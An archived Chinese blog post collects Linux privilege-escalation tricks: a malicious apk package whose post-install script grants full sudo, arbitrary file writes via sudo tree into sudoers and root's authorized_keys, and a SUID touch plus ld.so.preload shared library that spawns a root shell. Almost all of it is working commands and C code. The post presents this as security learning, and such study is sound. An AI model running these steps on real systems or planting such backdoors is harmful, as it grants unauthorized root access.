---
title: suid sudo提权收集
author: the0n3
blog_name: the0n3
blog_url: https://the0n3.top/
source_url: https://the0n3.top/posts/suid-sudo-collect
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags:
- SUID
- sudo
summary: SUID / sudo 提权技巧收集：三种把普通命令变成提权原语的方法——sudo apk 借助恶意包 post-install 脚本以 root 执行命令、sudo tree --fromfile 任意文件写入（可改 sudoers、authorized_keys）、suid
  touch 配合 umask 000 写...
license: 版权归原作者所有
content_hash: sha256:90ccbd69aa4a07361ee5dc0d6d9adf77d4def5cbf53dea792b00b4beef2214a1
---

> **原文标题**：suid sudo提权收集
> **作者 / 博客**：the0n3（[the0n3](https://the0n3.top/)）
> **原文链接**：<https://the0n3.top/posts/suid-sudo-collect>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布于: 2026-07-26 15:08
· 更新于: 2026-10-18 20:04

## apk 提权

准备sudo或suid apk环境

```bash
apk add sudo
adduser demo
echo 'demo ALL=(ALL) NOPASSWD: /sbin/apk' >> /etc/sudoers.d/demo-apk
```

构造恶意安装包，准备利用.post-install脚本，在apk安装后会触发执行恶意脚本

```bash
mkdir -p /tmp/evil3 && cd /tmp/evil3

cat > post.sh <<'EOF'
#!/bin/sh
# 以 root 身份执行的 payload：给当前用户添加完整 sudo 权限
echo "demo ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/demo-own
chmod 0440 /etc/sudoers.d/demo-own
EOF

chmod +x post.sh
```

构建合法的 v3 恶意包

```bash
apk mkpkg \
  --info "name:evil-pwn" \
  --info "version:1.0.0-r0" \
  --info "arch:x86_64" \
  --script post-install:post.sh \
  --output evil-pwn.apk
```

sudo apk 安装恶意包

```bash
# --allow-untrusted 跳过签名验证
sudo apk add --allow-untrusted /tmp/evil3/evil-pwn.apk
```

![](./images/01.webp)

## tree 提权

sudo tree 提权

```bash
admin@debian:/tmp$ cd /tmp
admin@debian:/tmp$ echo 'ALL ALL=(ALL) NOPASSWD: ALL' > '#a'
admin@debian:/tmp$ sudo /usr/bin/tree --fromfile --noreport -i -N '#a' -o /tmp/b
```

输出文件第一行会保留读取的文件名，可以通过給文件名加上 # 起到注释作用，在一些按行解析的配置文件里并不是必须的，如 sudoers 、authorized_keys 、passwd、shadow等配置文件按行解析，错误行不影响其他行生效

![](./images/02.webp)

写入新的 sudo 规则

```bash
admin@debian:/tmp$ cd /tmp
admin@debian:/tmp$ echo 'ALL ALL=(ALL) NOPASSWD: ALL' > /tmp/a
admin@debian:/tmp$ sudo /usr/bin/tree --fromfile --noreport -i -N /tmp/a -o /etc/sudoers.d/demo-all
```

![](./images/03.webp)

写入公钥

```bash
admin@debian:/tmp$ cd /tmp
admin@debian:/tmp$ echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDb16r5xngn0dEVnW0dVEbc8hO84MvlE3o73qUZo+BJx ssh-ed25519-20260726153337' > /tmp/a
admin@debian:/tmp$ sudo /usr/bin/tree --fromfile --noreport -i -N /tmp/a -o /root/.ssh/authorized_keys
```

![](./images/04.webp)

## touch 提权

suid touch 提权

touch 默认创建的文件权限是 666，umask 022 的情况下，创建的文件权限是 644，umask 000 的情况下，创建的文件权限是 666，此时可以允许其他用户写入，但常见利用的方案如sudo、cron、ssh会因为权限松散拒绝生效

![](./images/05.webp)

ld.so.preload在666权限下仍然可以生效，在二进制文件执行前加载执行共享库。此方案适用范围：glibc 系 Linux：Debian、Ubuntu、Kali、CentOS，不适用范围：musl 系 Linux：Alpine

```bash
cat > /tmp/pe.c << 'EOF'
// gcc -fPIC -shared -o /tmp/pe.so /tmp/pe.c -nostartfiles
#include <unistd.h>

__attribute__((constructor))
void pwn()
{
    unlink("/etc/ld.so.preload");
    setuid(0);
    setgid(0);
    execl("/bin/sh","sh",(char *)0);
}
EOF
```

编译生成共享库：

```bash
gcc -fPIC -shared -o /tmp/pe.so /tmp/pe.c -nostartfiles
```

写入到 /etc/ld.so.preload 文件中

```bash
umask 000
./touch /etc/ld.so.preload
cat > /etc/ld.so.preload << 'EOF'
/tmp/pe.so
EOF
su
```

![](./images/06.webp)

参考：

- [touch 命令 suid 也能提权？教你一招基于库文件劫持的提权攻击！](https://blog.csdn.net/2301_79518550/article/details/145423339)

标签:
[#SUID](/tags/SUID/)
[#sudo](/tags/sudo/)

推荐阅读
